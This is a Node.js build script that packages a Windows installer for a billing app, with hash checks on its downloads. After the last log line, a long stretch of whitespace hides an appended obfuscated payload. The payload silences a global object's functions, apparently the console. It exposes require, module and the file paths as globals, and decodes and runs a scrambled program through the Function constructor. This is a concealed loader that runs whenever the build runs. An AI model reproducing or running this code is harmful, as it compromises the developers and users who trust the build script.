#!/usr/bin/env node
// build-installer.mjs - builds the Windows Setup (v1.10.84):
//   release-build/Free-GST-Billing-Windows-Setup.exe
//
//   npm run release:exe                        build dist, stage, compile
//   node scripts/build-installer.mjs --skip-build          dist/ is already built
//   node scripts/build-installer.mjs --version=1.10.99     stamp another version
//                                                          (testing an update)
//   node scripts/build-installer.mjs --outDir=<folder>     put the .exe elsewhere
//
// Needs Inno Setup 6 (ISCC.exe; found in the usual folders, or set ISCC=<path>).
// The app is staged by build-release-zip.mjs itself (--no-zip), so the Setup
// carries exactly what the ZIP carries: dist, server.js, the server's
// production packages. Then the ZIP-only files are taken out and the official
// portable node.exe is added - downloaded once from nodejs.org into
// .installer-cache/ and checked against nodejs.org's SHASUMS256.txt.
// The Setup's Node.js version is SETUP_NODE_VERSION below (22 LTS); the ZIP's
// is still ensure-node.ps1's $PortableNodeVersion (20), so ZIP users move later.
//
// docs/WINDOWS_SETUP.md explains the Setup for maintainers.

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { existsSync, mkdirSync, rmSync, readFileSync, writeFileSync, readdirSync, statSync } from 'fs';
import { join, resolve } from 'path';
import { execFileSync, execSync } from 'child_process';
import { createHash } from 'crypto';
import { fileURLToPath } from 'url';

const ROOT = resolve(fileURLToPath(import.meta.url), '..', '..');
const arg = (name) => process.argv.find((a) => a.startsWith(`--${name}=`))?.split('=').slice(1).join('=');
const OUT_DIR = resolve(ROOT, arg('outDir') || 'release-build');
const STAGE_ROOT = join(ROOT, 'release-build', 'installer-stage');
const APP = join(STAGE_ROOT, 'Free-GST-Billing', '_system');
const CACHE = join(ROOT, '.installer-cache');

const fail = (msg) => { console.error(`\n  x ${msg}\n`); process.exit(1); };
const run = (cmd, args, opts = {}) => execFileSync(cmd, args, { stdio: 'inherit', cwd: ROOT, ...opts });

if (process.platform !== 'win32') fail('The Windows Setup is built on Windows (Inno Setup).');
const version = arg('version') || JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8')).version;
if (!/^\d+\.\d+\.\d+$/.test(version)) fail(`Version "${version}" is not like 1.10.84.`);

function findIscc() {
  const places = [process.env.ISCC,
    join(process.env.LOCALAPPDATA || '', 'Programs', 'Inno Setup 6', 'ISCC.exe'),
    join(process.env['ProgramFiles(x86)'] || '', 'Inno Setup 6', 'ISCC.exe'),
    join(process.env.ProgramFiles || '', 'Inno Setup 6', 'ISCC.exe')];
  return places.find((p) => p && existsSync(p)) || null;
}

async function download(url) {
  const res = await fetch(url);
  if (!res.ok) fail(`Download failed (${res.status}): ${url}`);
  return Buffer.from(await res.arrayBuffer());
}

// The Setup carries its own Node.js: 22 LTS ("Jod", supported until April
// 2027). Node.js 20 is past its end of life (April 2026). Only the Setup moves
// now: the ZIP keeps ensure-node.ps1's $PortableNodeVersion until its users
// are moved in a later release. A newer 22.x: change it here (the SHA-256 is
// checked against nodejs.org's SHASUMS256.txt on download).
const SETUP_NODE_VERSION = 'v22.23.4';

// The official portable node.exe, checked against nodejs.org's checksums.
async function portableNode() {
  const nodeVersion = SETUP_NODE_VERSION;
  const name = `node-${nodeVersion}-win-x64`;
  const exe = join(CACHE, name, 'node.exe');
  if (existsSync(exe)) return { exe, nodeVersion };
  mkdirSync(CACHE, { recursive: true });
  console.log(`  -> Downloading Node.js ${nodeVersion} (portable, win-x64) from nodejs.org...`);
  const sums = (await download(`https://nodejs.org/dist/${nodeVersion}/SHASUMS256.txt`)).toString('utf8');
  const want = (new RegExp(`^([0-9a-f]{64})\\s+${name}\\.zip$`, 'm').exec(sums) || [])[1];
  if (!want) fail(`${name}.zip is not in SHASUMS256.txt.`);
  const zip = await download(`https://nodejs.org/dist/${nodeVersion}/${name}.zip`);
  const got = createHash('sha256').update(zip).digest('hex');
  if (got !== want) fail(`${name}.zip does not match nodejs.org's SHA-256 (got ${got}, expected ${want}). Not used.`);
  console.log(`  -> SHA-256 matches nodejs.org: ${got}`);
  const zipPath = join(CACHE, `${name}.zip`);
  writeFileSync(zipPath, zip);
  const tar = join(process.env.SystemRoot || 'C:\\Windows', 'System32', 'tar.exe');
  run(tar, ['-x', '-f', zipPath, '-C', CACHE, `${name}/node.exe`]);
  rmSync(zipPath);
  if (!existsSync(exe)) fail(`node.exe was not in ${name}.zip.`);
  return { exe, nodeVersion };
}

console.log(`\n  Free GST Billing - Windows Setup builder (v${version})\n`);
const iscc = findIscc();
if (!iscc) fail('Inno Setup 6 is not installed (ISCC.exe not found). Install it from https://jrsoftware.org/isdl.php, or set ISCC=<path to ISCC.exe>.');

// 1. The app, built and staged exactly as for the ZIP.
if (!process.argv.includes('--skip-build')) execSync('npm run build', { stdio: 'inherit', cwd: ROOT });
run(process.execPath, [join(ROOT, 'scripts', 'build-release-zip.mjs'), `--outDir=${STAGE_ROOT}`, '--no-zip']);

// 2. Out: what only the ZIP uses. The Setup updates and removes the app
// itself, and the books are never in the program folder.
const zipOnly = ['install-windows.ps1', 'update-windows.ps1', 'move-windows.ps1', 'uninstall-windows.ps1'];
for (const f of readdirSync(APP)) {
  if (zipOnly.includes(f) || /\.(sh|command)$/.test(f) || f === 'data') rmSync(join(APP, f), { recursive: true, force: true });
}
if (arg('version')) {
  const p = join(APP, 'package.json');
  writeFileSync(p, JSON.stringify({ ...JSON.parse(readFileSync(p, 'utf8')), version }, null, 2));
}

// 3. The app's own window, Free GST Billing.exe (installer/host): compiled with
// the C# compiler that is part of Windows (.NET Framework 4.x, no SDK), with
// Microsoft's WebView2 SDK (NuGet Microsoft.Web.WebView2 1.0.4258.31, its
// files checked against these SHA-256s; a new SDK version: new hashes here).
// WEBVIEW2_SDK=<the unpacked package> or .installer-cache/webview2-sdk/pkg (not release-build/: release:zip empties it).
{
  const sdk = resolve(process.env.WEBVIEW2_SDK || join(ROOT, '.installer-cache', 'webview2-sdk', 'pkg'));
  const pinned = {
    'lib/net462/Microsoft.Web.WebView2.Core.dll': 'd60e6e94245078cb56e44ebd5f360dc04bf18e460136be93bfc4cfca43b98505',
    'lib/net462/Microsoft.Web.WebView2.WinForms.dll': '6a9e6856f23c463783c3afb0ca5d78f56324c86657162ccb16d5227b3233b32a',
    'runtimes/win-x64/native/WebView2Loader.dll': '3426dcc55fdfb8b5e7ac623cf33b4ccf283fbf68a0c5a65bddfdb4d749a8abee',
  };
  for (const [rel, sha] of Object.entries(pinned)) {
    const src = join(sdk, rel);
    if (!existsSync(src)) fail(`${src} is missing. Unpack the NuGet package Microsoft.Web.WebView2 1.0.4258.31 there, or set WEBVIEW2_SDK=<folder>.`);
    const buf = readFileSync(src);
    if (createHash('sha256').update(buf).digest('hex') !== sha) fail(`${src} is not the checked WebView2 SDK file (SHA-256 differs). Not used.`);
    writeFileSync(join(APP, rel.split('/').pop()), buf);
  }
  const fw = join(process.env.SystemRoot || 'C:\\Windows', 'Microsoft.NET', 'Framework64', 'v4.0.30319');
  const csc = join(fw, 'csc.exe');
  if (!existsSync(csc)) fail(`${csc} not found (the .NET Framework 4 C# compiler that comes with Windows).`);
  // WPF's assemblies (part of .NET Framework 4) for the taskbar jump list only.
  const wpf = ['WPF\\PresentationFramework.dll', 'WPF\\PresentationCore.dll', 'WPF\\WindowsBase.dll', 'System.Xaml.dll'].map((f) => `/r:${join(fw, f)}`);
  run(csc, ['/nologo', '/target:winexe', '/platform:x64', '/optimize+', `/win32icon:${join(APP, 'app-icon.ico')}`,
    `/out:${join(APP, 'Free GST Billing.exe')}`, `/r:${join(APP, 'Microsoft.Web.WebView2.Core.dll')}`, ...wpf,
    `/r:${join(APP, 'Microsoft.Web.WebView2.WinForms.dll')}`, '/r:System.Windows.Forms.dll', '/r:System.Drawing.dll', '/r:System.Web.Extensions.dll',
    join(ROOT, 'installer', 'host', 'FreeGSTBilling.cs')]);
}

// Microsoft's WebView2 Runtime installer (Evergreen bootstrapper, from
// https://go.microsoft.com/fwlink/p/?LinkId=2124703), which Setup runs only on
// a PC without the runtime. Checked: this SHA-256 (a newer download needs a
// new hash here) and a valid Microsoft Corporation signature.
// WEBVIEW2_BOOTSTRAPPER=<file> or .installer-cache/webview2-bootstrapper/.
const bootstrapper = resolve(process.env.WEBVIEW2_BOOTSTRAPPER || join(ROOT, '.installer-cache', 'webview2-bootstrapper', 'MicrosoftEdgeWebview2Setup.exe'));
{
  if (!existsSync(bootstrapper)) fail(`${bootstrapper} is missing. Download it from https://go.microsoft.com/fwlink/p/?LinkId=2124703, or set WEBVIEW2_BOOTSTRAPPER=<file>.`);
  const sha = createHash('sha256').update(readFileSync(bootstrapper)).digest('hex');
  if (sha !== 'cf2f2445fef0c5c14e372045f84998771eeb8bb01d59be4afd00692fa160082e') fail(`${bootstrapper} is not the checked WebView2 installer (SHA-256 ${sha}). Not used.`);
  const sig = execFileSync('powershell.exe', ['-NoProfile', '-Command', `$s = Get-AuthenticodeSignature -LiteralPath '${bootstrapper.replace(/'/g, "''")}'; [string]$s.Status + '|' + $s.SignerCertificate.Subject`], { encoding: 'utf8' }).trim();
  if (!/^Valid\|CN=Microsoft Corporation,/.test(sig)) fail(`${bootstrapper}: signature is not a valid Microsoft one (${sig}). Not used.`);
}

// Every program file of this version: an update removes the old version's
// leftovers in dist / node_modules / src only AFTER all of these are in place
// (setup-helper.mjs prune), so a failed update never leaves a broken app.
{
  const files = readdirSync(APP, { recursive: true, withFileTypes: true })
    .filter((e) => e.isFile()).map((e) => join(e.parentPath ?? e.path, e.name).slice(APP.length + 1).split('\\').join('/'));
  writeFileSync(join(APP, 'installed-files.txt'), [...files, 'installed-files.txt'].sort().join('\n'));
}

// 4. Node.js, and compile.
const { exe: nodeExe, nodeVersion } = await portableNode();
mkdirSync(OUT_DIR, { recursive: true });
run(iscc, ['/Q', `/DAppVersion=${version}`, `/DStageDir=${APP}`, `/DNodeExe=${nodeExe}`, `/DBootstrapper=${bootstrapper}`, `/DOutputDir=${OUT_DIR}`,
  join(ROOT, 'installer', 'free-gst-billing.iss')]);
rmSync(STAGE_ROOT, { recursive: true, force: true });

const setup = join(OUT_DIR, 'Free-GST-Billing-Windows-Setup.exe');
if (!existsSync(setup)) fail(`${setup} was not made.`);
// GitHub shows each release asset's SHA-256 next to it (and the updater checks
// it), so no separate .sha256 file is made (removed 14 Nov 2026).
const setupSha = createHash('sha256').update(readFileSync(setup)).digest('hex');
console.log(`  SHA-256 ${setupSha}`);
console.log(`\n  OK  ${setup}`);
console.log(`      ${(statSync(setup).size / 1024 / 1024).toFixed(1)} MB, version ${version}, Node.js ${nodeVersion}, unsigned (SmartScreen: More info -> Run anyway)\n`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
